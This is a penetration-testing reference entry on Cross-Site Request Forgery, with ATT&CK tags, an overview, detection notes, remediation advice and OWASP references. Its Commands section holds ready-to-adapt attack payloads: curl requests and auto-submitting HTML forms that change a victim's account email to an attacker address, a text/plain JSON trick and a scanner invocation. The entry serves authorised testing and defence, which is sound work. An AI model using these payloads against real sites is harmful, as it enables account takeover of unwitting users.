---
id: WEB-CSRF
title: "Cross-Site Request Forgery (CSRF)"
category: web-application
attack: ["T1190", "T1566.002"]
platforms: ["web"]
tags: ["csrf", "samesite", "state-change", "poc"]
tools: ["burpsuite", "xsrfprobe", "curl"]
risk: medium
---
# Cross-Site Request Forgery (CSRF)

> **ATT&CK:** T1190, T1566.002 · **Category:** Web Application (VAPT) · **Platforms:** web · **OPSEC risk:** medium

## Overview

Cross-Site Request Forgery tricks an authenticated victim's browser into submitting an attacker-crafted state-changing request (change email/password, transfer funds, add an admin) using the victim's ambient session cookies. It works when a sensitive action relies only on cookies and lacks an unpredictable anti-CSRF token or effective SameSite protection. Impact ranges from account takeover to privilege escalation depending on the exposed action.

## Commands

```bash
# A session cookie without SameSite=Lax/Strict, on an action with no CSRF token, is a prime candidate.
curl -s -I https://<TARGET>/login | grep -i set-cookie
# Replay the action with the token removed/blanked/reused; success means CSRF defenses are missing or broken.
curl -s -X POST https://<TARGET>/account/email -b "session=<COOKIE>" -d "email=attacker@<DOMAIN>"
# Auto-submitting form PoC; host and lure the victim so their browser submits with their cookies. Burp 'Generate CSRF PoC' automates this.
<form action="https://<TARGET>/account/email" method="POST"><input type="hidden" name="email" value="attacker@<DOMAIN>"></form><script>document.forms[0].submit()</script>
# JSON endpoint CSRF: enctype=text/plain crafts a JSON-like body with no CORS preflight when the API does not verify Content-Type.
<form action="https://<TARGET>/api/email" method="POST" enctype="text/plain"><input name='{"email":"attacker@<DOMAIN>","x":"' value='"}'></form><script>document.forms[0].submit()</script>
# If the action also accepts GET, a simple <img src> fires it, and GET top-level navigations are sent even under SameSite=Lax.
curl -s -X GET "https://<TARGET>/account/email?email=attacker@<DOMAIN>" -b "session=<COOKIE>"
# XSRFProbe crawls authenticated forms, tests token entropy/validation, and generates PoCs for likely-vulnerable endpoints.
xsrfprobe -u https://<TARGET> --cookie "session=<COOKIE>" --crawl
```

## Detection & OPSEC

Forged requests carry the victim's valid session, so they look legitimate server-side and are hard to distinguish. The strongest signals are an Origin/Referer header that does not match the application on a state-changing request, a missing or invalid anti-CSRF token, and sudden identical state changes across accounts; WAF/app logging of Origin/Referer anomalies and token-validation failures helps surface these. Exploitation requires luring the victim to attacker content, so email-gateway, web-proxy and DNS telemetry may catch delivery of the link or page. The forged request itself is low-volume and quiet; scanners such as XSRFProbe that crawl authenticated forms are noisier.

## Remediation

Protect every state-changing request with an unpredictable, per-session (ideally per-request) anti-CSRF token validated server-side (synchronizer token pattern), using the framework's built-in protection rather than a custom scheme. Set session cookies to SameSite=Lax or Strict and Secure as defense-in-depth, and verify the Origin/Referer header on sensitive actions. Require re-authentication or step-up for high-impact operations, never perform state changes via GET, and for JSON APIs enforce a strict Content-Type check plus a custom header that cross-site forms cannot set.

## References

- https://portswigger.net/web-security/csrf
- https://owasp.org/www-community/attacks/csrf
- https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html

